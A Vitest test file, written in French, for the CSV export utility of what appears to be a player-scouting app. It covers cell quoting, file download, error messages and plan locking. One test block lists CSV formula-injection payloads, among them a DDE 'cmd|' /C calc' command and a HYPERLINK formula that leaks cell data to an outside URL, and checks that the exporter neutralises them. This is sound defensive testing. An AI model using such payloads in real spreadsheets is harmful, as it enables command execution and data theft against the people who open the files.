import { afterEach, describe, expect, it, vi } from 'vitest';
import { buildCsv, csvCell, exportToCSV } from './exportUtils';
import { parseEntitlements, setEntitlements } from '../services/entitlements';
import { publicSummary, resolveEntitlements } from '../server/entitlements/plans';
import { PlayerData } from '../types';

describe('csvCell : valeurs ordinaires inchangées', () => {
  it('texte entre guillemets, guillemets doublés, nombres et valeurs absentes tels quels', () => {
    expect(csvCell('Joueur Fictif')).toBe('"Joueur Fictif"');
    expect(csvCell('Le "Renard"')).toBe('"Le ""Renard"""');
    expect(csvCell('Ligue, Nord')).toBe('"Ligue, Nord"');
    expect(csvCell(12)).toBe('12');
    expect(csvCell(-0.35)).toBe('-0.35');
    expect(csvCell(0)).toBe('0');
    expect(csvCell(true)).toBe('true');
    expect(csvCell(null)).toBe('');
    expect(csvCell(undefined)).toBe('');
    expect(csvCell('')).toBe('""');
  });

  it('nombre écrit en texte : jamais neutralisé', () => {
    expect(csvCell('-3.5')).toBe('"-3.5"');
    expect(csvCell('+2')).toBe('"+2"');
    expect(csvCell('-1,25')).toBe('"-1,25"');
    expect(csvCell('-.5')).toBe('"-.5"');
    expect(csvCell('-1e3')).toBe('"-1e3"');
  });

  it('caractères spéciaux hors début de cellule : inchangés', () => {
    expect(csvCell('A-B')).toBe('"A-B"');
    expect(csvCell('note = à revoir')).toBe('"note = à revoir"');
    expect(csvCell('contact@club-fictif.test')).toBe('"contact@club-fictif.test"');
  });
});

describe('csvCell : injection de formules neutralisée', () => {
  it.each([
    ['=1+1', `"'=1+1"`],
    ['=HYPERLINK("https://exemple.invalid/?x="&A1,"Voir")', `"'=HYPERLINK(""https://exemple.invalid/?x=""&A1,""Voir"")"`],
    ['+SUM(A1:A9)', `"'+SUM(A1:A9)"`],
    ['-2+3+cmd|\' /C calc\'!A0', `"'-2+3+cmd|' /C calc'!A0"`],
    ['@SUM(A1)', `"'@SUM(A1)"`],
    ['\t=1+1', `"'\t=1+1"`],
    ['\r=1+1', `"'\r=1+1"`],
    ['-', `"'-"`],
  ])('%j', (value, expected) => {
    expect(csvCell(value)).toBe(expected);
  });
});

describe('buildCsv', () => {
  it('en-têtes puis une ligne par joueur, cellule vide pour une valeur absente, notes piégées neutralisées', () => {
    const players = [
      { Player: 'Joueur Fictif', Team: 'Club Fictif', Age: 21, 'Market value': undefined, notes: '=1+1' },
      { Player: '@Joueur', Team: 'Club "B"', Age: 30, 'Market value': 1500000, notes: 'RAS' },
    ] as unknown as PlayerData[];
    expect(buildCsv(players, ['Player', 'Team', 'Age', 'Market value', 'notes'])).toBe([
      '"Player","Team","Age","Market value","notes"',
      `"Joueur Fictif","Club Fictif",21,,"'=1+1"`,
      `"'@Joueur","Club ""B""",30,1500000,"RAS"`,
    ].join('\n'));
  });
});

describe('exportToCSV : fichier remis et compte rendu', () => {
  const players = [
    { Player: 'Élian Marchetti', Team: 'Club Fictif', Age: 23, 'Minutes played': 1234, Note: '=1+1' },
    { Player: 'Noé "Le Mur" Valcourt', Team: 'Union Imaginaire', Age: undefined, 'Minutes played': 0, Note: null },
  ] as unknown as PlayerData[];

  /** Faux document et fausse API de fichiers : capture le contenu du Blob et le nom du fichier téléchargé */
  function fakeDownload() {
    const captured: { parts?: unknown[]; type?: string; name?: string; clicks: number; revoked: number } = { clicks: 0, revoked: 0 };
    vi.stubGlobal('Blob', class { constructor(parts: unknown[], options: { type: string }) { captured.parts = parts; captured.type = options.type; } });
    vi.stubGlobal('URL', { createObjectURL: () => 'blob:fictif', revokeObjectURL: () => { captured.revoked += 1; } });
    const link = { href: '', download: '', click: () => { captured.clicks += 1; captured.name = link.download; } };
    vi.stubGlobal('document', { createElement: () => link, body: { appendChild: () => {}, removeChild: () => {} } });
    return captured;
  }
  afterEach(() => { vi.unstubAllGlobals(); vi.useRealTimers(); setEntitlements(null); });

  it('contenu inchangé : BOM, virgules, colonnes de la première ligne dans leur ordre, valeurs absentes vides', () => {
    vi.useFakeTimers(); vi.setSystemTime(new Date('2026-12-04T12:00:00.000Z'));
    const captured = fakeDownload();
    const notify = vi.fn();
    const result = exportToCSV(players, 'watchlist', undefined, notify);
    expect(result).toEqual({ ok: true, rows: 2, fileName: 'watchlist_2026-12-04.csv' });
    expect(captured.name).toBe('watchlist_2026-12-04.csv');
    expect(captured.type).toBe('text/csv;charset=utf-8;');
    expect(captured.parts).toEqual(['\ufeff"Player","Team","Age","Minutes played","Note"\n"Élian Marchetti","Club Fictif",23,1234,"\'=1+1"\n"Noé ""Le Mur"" Valcourt","Union Imaginaire",,0,']);
    expect(captured.clicks).toBe(1);
    expect(captured.revoked).toBe(1);
    expect(notify).not.toHaveBeenCalled();
  });

  it('le compte rendu ne change pas le fichier : même contenu avec ou sans fonction de message', () => {
    vi.useFakeTimers(); vi.setSystemTime(new Date('2026-12-04T12:00:00.000Z'));
    const first = fakeDownload(); exportToCSV(players, 'watchlist');
    const second = fakeDownload(); exportToCSV(players, 'watchlist', undefined, () => {});
    expect(second.parts).toEqual(first.parts);
    expect(second.name).toBe(first.name);
  });

  it('colonnes choisies : seules ces colonnes, dans l\'ordre demandé', () => {
    const captured = fakeDownload();
    exportToCSV(players, 'export', ['Team', 'Player'], () => {});
    expect(captured.parts).toEqual(['\ufeff"Team","Player"\n"Club Fictif","Élian Marchetti"\n"Union Imaginaire","Noé ""Le Mur"" Valcourt"']);
  });

  it('aucune ligne : aucun fichier, motif rendu et transmis', () => {
    const captured = fakeDownload();
    const notify = vi.fn();
    expect(exportToCSV([], 'watchlist', undefined, notify)).toEqual({ ok: false, reason: 'empty', message: 'Aucun joueur à exporter' });
    expect(notify).toHaveBeenCalledWith('Aucun joueur à exporter');
    expect(captured.clicks).toBe(0);
  });

  it('export absent de l\'offre : aucun fichier, motif de l\'offre', () => {
    const captured = fakeDownload();
    setEntitlements(parseEntitlements(JSON.parse(JSON.stringify(publicSummary(resolveEntitlements({ owner: false, assignment: { plan: 'free', validUntil: null }, now: Date.UTC(2026, 11, 4), rights: [] }), [])))));
    const notify = vi.fn();
    const result = exportToCSV(players, 'watchlist', undefined, notify);
    expect(result).toMatchObject({ ok: false, reason: 'locked' });
    expect(notify).toHaveBeenCalledTimes(1);
    expect(notify.mock.calls[0][0]).toMatch(/^Export CSV : fonction /);
    expect(captured.parts).toBeUndefined();
    expect(captured.clicks).toBe(0);
  });

  it('création du fichier impossible : message clair, sans exception', () => {
    fakeDownload();
    vi.stubGlobal('Blob', class { constructor() { throw new Error('quota'); } });
    const notify = vi.fn();
    expect(exportToCSV(players, 'watchlist', undefined, notify)).toEqual({ ok: false, reason: 'failed', message: 'Le fichier CSV n\'a pas pu être créé. Réessayez.' });
    expect(notify).toHaveBeenCalledWith('Le fichier CSV n\'a pas pu être créé. Réessayez.');
  });

  it('sans fonction de message : la boîte d\'alerte du navigateur, comme avant', () => {
    fakeDownload();
    const alertSpy = vi.fn();
    vi.stubGlobal('alert', alertSpy);
    exportToCSV([], 'players');
    expect(alertSpy).toHaveBeenCalledWith('Aucun joueur à exporter');
  });
});
